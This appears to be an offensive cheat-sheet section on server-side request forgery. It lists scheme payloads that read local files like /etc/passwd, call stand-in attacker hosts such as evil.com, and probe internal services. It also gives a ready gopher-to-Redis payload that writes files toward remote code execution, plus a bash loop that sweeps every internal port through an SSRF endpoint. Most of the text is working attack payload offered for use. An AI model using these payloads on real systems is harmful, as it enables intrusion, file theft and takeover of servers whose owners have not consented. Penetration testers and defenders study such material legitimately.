# Protocol/scheme payloads

Once you have any request primitive, try non-HTTP schemes — filters frequently only pattern-match
strings and never check the scheme at all.

- **`file://`** — read local files: `file:///etc/passwd`, `file://\/\/etc/passwd`
- **`http://`** — arbitrary web fetch / internal port scanning:
  `ssrf.php?url=http://127.0.0.1:22`, `:80`, `:443`
- **`gopher://`** — craft raw TCP payloads to text-based protocols, e.g. SMTP:
  `gopher://localhost:25/_MAIL%20FROM:<attacker@example.com>%0D%0A` — high value against
  Redis/Memcache/FastCGI-style internal services
- **`dict://`** — probe DICT-protocol services:
  `dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n>`, e.g.
  `ssrf.php?url=dict://attacker:11111/`
- **`sftp://`** — `ssrf.php?url=sftp://evil.com:11111/`
- **`tftp://`** (UDP) — `ssrf.php?url=tftp://evil.com:12346/TESTUDPPACKET`
- **`ldap://`** — `ssrf.php?url=ldap://localhost:11211/%0astats%0aquit`
- **`netdoc://`** — Java wrapper for payloads needing literal `\n`/`\r`:
  `ssrf.php?url=netdoc:///etc/passwd`
- **`jar:scheme://domain/path!/`** — fully blind (no output): `jar:http://127.0.0.1!/`,
  `jar:https://127.0.0.1!/`, `jar:ftp://127.0.0.1!/`

## Gopher → Redis RCE (concrete example)

The classic Redis-via-Gopher primitive: writes an attacker-controlled key, then abuses
`CONFIG SET` to redirect Redis's own RDB snapshot (`SAVE`) to write a file on disk (e.g. a cron
job or webshell, depending on what's writable/executable on the target). Decoded, this sends
`SET ssrfkey "Hello SSRF"`, `CONFIG SET dir /tmp/`, `CONFIG SET dbfilename redis.dump`, `SAVE`,
`QUIT` as raw Redis protocol commands:

```
gopher://127.0.0.1:6379/_SET%20ssrfkey%20%22Hello%20SSRF%22%0D%0ACONFIG%20SET%20dir%20%2Ftmp%2F%0D%0ACONFIG%20SET%20dbfilename%20redis.dump%0D%0ASAVE%0D%0AQUIT
```

Adapt `dir`/`dbfilename` to a path the target application will actually execute from (e.g. a
webroot or cron directory) to escalate from "wrote a file" to RCE — this is target-specific and
needs recon of the filesystem layout first. For building custom gopher payloads against other
services (MySQL, SMTP, FastCGI, etc.), use a generator like Gopherus rather than hand-crafting the
raw protocol bytes.

## SSRF port-scan helper (concrete example)

Bash loop for internal port sweeps once you have a URL-based SSRF primitive that reflects
response differences (status, length, or timing) by port:

```bash
for port in {1..65535}; do
  curl -s -o /dev/null -w "%{http_code}\n" "https://target.com/api?url=http://127.0.0.1:$port" \
    | grep -qv '000' && echo "Port $port responded"
done
```

Prefer a proper async scanner (e.g. a small `asyncio`/`aiohttp` script, or route the scan through
existing tools) over this serial loop for anything beyond a quick spot-check — it's slow and easy
to get rate-limited on.
